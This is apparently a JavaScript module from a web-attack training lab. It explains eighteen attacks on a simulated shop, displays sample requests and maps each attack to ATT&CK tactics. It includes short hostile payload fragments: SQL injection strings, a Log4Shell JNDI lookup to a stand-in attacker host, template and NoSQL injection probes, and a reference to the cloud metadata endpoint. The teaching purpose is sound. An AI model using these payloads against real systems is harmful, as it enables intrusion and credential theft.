// Plain-English explanations for every attack in the lab, so a viewer can
// understand what each attack is, see the real payloads it sends, and know
// what an attacker would gain. Keyed by attack id (see attacks.js).
import { ATTACKS } from './attacks.js';

export const EXPLAIN = {
  recon: { how: 'An automated scanner requests hundreds of common secret paths (config files, backups, version-control folders, admin panels) to find something the site left exposed.', impact: 'A single exposed .env or .git folder can hand over database passwords, API keys and source code.' },
  sqli: { how: "The product-id parameter is put straight into a database query. By adding SQL (like ' OR '1'='1 or UNION SELECT), the attacker rewrites the query to bypass checks or read other tables.", impact: 'Dump the entire user table (emails and password hashes), log in as anyone, or delete data.' },
  xss: { how: 'The search box echoes your input back into the page. A <script> or an onerror handler in the search term then runs as JavaScript in the next visitor’s browser.', impact: 'Steal session cookies, take over accounts, or show a fake login form on the real site.' },
  'xss-stored': { how: 'A script is submitted as a product review and saved. Every shopper who later views that product loads and runs the attacker’s script.', impact: 'Mass account takeover: one planted review attacks every visitor, including admins.' },
  cmdi: { how: 'The status page runs a ping command with a host you supply. Adding shell characters (; | $( )) makes the server run extra commands as well.', impact: 'Run any command on the server: read files, open a reverse shell, pivot into the internal network.' },
  traversal: { how: 'The invoice download takes a file name. Using ../ sequences (often URL-encoded) walks out of the invoices folder to read any file on disk.', impact: 'Read /etc/passwd, configuration files with secrets, or private keys.' },
  ssrf: { how: 'The stock checker fetches a supplier URL you provide. Pointing it at an internal address makes the server fetch things only it can reach.', impact: 'Steal cloud credentials from the metadata endpoint (169.254.169.254) or reach internal admin pages.' },
  log4shell: { how: 'A string like ${jndi:ldap://attacker/a} placed in a header is resolved by a vulnerable Java logger, which fetches and runs attacker code (CVE-2021-44228).', impact: 'Full remote code execution from a single header, no login needed.' },
  ssti: { how: 'The e-mail template preview renders your input as a template. {{7*7}} returning 49 proves the server evaluates it; object-traversal payloads then reach code execution.', impact: 'Run code on the server and read its memory and environment.' },
  xxe: { how: 'The bulk import parses XML. A DOCTYPE with an external entity makes the parser read local files or make requests on the attacker’s behalf.', impact: 'Read server files and reach internal services.' },
  nosqli: { how: 'The login sends email and password as JSON. Replacing a value with an operator object like {"$ne": null} makes the database match any record.', impact: 'Log in without a valid password.' },
  upload: { how: 'The avatar upload accepts files. A PHP or JSP web shell disguised as an image, with a double extension, becomes a script the server will run.', impact: 'A web shell gives the attacker a permanent command console on the server.' },
  redirect: { how: 'The /go?url= link redirects wherever the parameter points. A phishing link that starts on the real NovaGear domain then bounces to the attacker’s site.', impact: 'Phishing that borrows your domain’s trust: the link really starts on novagear.shop.' },
  bruteforce: { how: 'One address tries a long list of common passwords against the admin account. No single request is malicious; the attack is the volume.', impact: 'Guess the admin password and take over the account. The real password is attempt 45 of 60.' },
  stuffing: { how: 'Leaked email:password pairs from other breaches are replayed across 32 addresses with one bot fingerprint, so per-IP limits never trigger.', impact: 'Take over any account that reused a leaked password.' },
  flood: { how: 'About 25 requests a second from one address hammer the search page, which hits the database on every call.', impact: 'Exhaust the server so real customers cannot use the site (denial of service).' },
  ddos: { how: 'Many addresses, each fast, all with the same client fingerprint, flood the home page together — a small botnet.', impact: 'Overwhelm the site from many sources at once; per-IP limits do not catch it.' },
  scraping: { how: 'A bot walks every product page and API record in order, twice, with no normal browsing in between.', impact: 'Competitors copy your whole catalogue and prices; it also costs server capacity.' },
};

const dec = s => { try { return decodeURIComponent(String(s).replace(/\+/g, ' ')); } catch { return String(s); } };

// A few real, readable example requests this attack will actually send.
export function samplePayloads(attack, n = 4) {
  const a = typeof attack === 'string' ? ATTACKS.find(x => x.id === attack) : attack;
  if (!a) return [];
  const plan = a.gen();
  if (!plan.length) return [];
  const step = Math.max(1, Math.floor(plan.length / n));
  const picks = [];
  for (let i = 0; i < plan.length && picks.length < n; i += step) picks.push(plan[i]);
  return picks.map(p => {
    let line = `${p.method} ${dec(p.path)}`;
    if (p.body) line += `  body: ${dec(p.body).slice(0, 120)}`;
    return line.length > 180 ? line.slice(0, 180) + '…' : line;
  });
}

// Kill-chain phase for each attack, mapped to the ATT&CK tactic, for live narration.
// [phase, tactic, one-line narration]
export const KILLCHAIN = {
  recon: ['Reconnaissance', 'TA0043 · T1595', 'Scanning for exposed files, backups and admin panels.'],
  sqli: ['Exploitation', 'TA0001 · T1190', 'SQL injection against the product lookup, trying to read the database.'],
  xss: ['Exploitation', 'TA0001 · T1189', 'Cross-site scripting in the search box, trying to run code in browsers.'],
  'xss-stored': ['Exploitation', 'TA0001 · T1189', 'Planting a script in a product review to hit every visitor.'],
  cmdi: ['Exploitation', 'TA0002 · T1059', 'Command injection on the status page, trying to run shell commands.'],
  traversal: ['Exploitation', 'TA0007 · T1083', 'Path traversal in the download, trying to read system files.'],
  ssrf: ['Exploitation', 'TA0001 · T1190', 'SSRF, trying to make the server fetch cloud credentials.'],
  log4shell: ['Exploitation', 'TA0001 · T1190', 'Log4Shell JNDI payloads in headers, trying for remote code execution.'],
  ssti: ['Exploitation', 'TA0001 · T1190', 'Template injection in the preview, trying to evaluate code server-side.'],
  xxe: ['Exploitation', 'TA0001 · T1190', 'XXE in the import, trying to read files through the XML parser.'],
  nosqli: ['Exploitation', 'TA0001 · T1190', 'NoSQL operator injection, trying to bypass the login.'],
  upload: ['Persistence', 'TA0003 · T1505.003', 'Uploading a web shell disguised as an image.'],
  redirect: ['Initial Access', 'TA0001 · T1566.002', 'Open redirect, abusing the trusted domain for phishing.'],
  bruteforce: ['Credential Access', 'TA0006 · T1110.001', 'Brute-forcing the admin password from one address.'],
  stuffing: ['Credential Access', 'TA0006 · T1110.004', 'Credential stuffing leaked passwords from 32 addresses.'],
  flood: ['Impact', 'TA0040 · T1499.002', 'HTTP flood from one source, trying to exhaust the server.'],
  ddos: ['Impact', 'TA0040 · T1499.002', 'Distributed flood from a botnet sharing one client fingerprint.'],
  scraping: ['Collection', 'TA0009 · T1213', 'A bot walking the whole catalogue in order to copy prices.'],
};
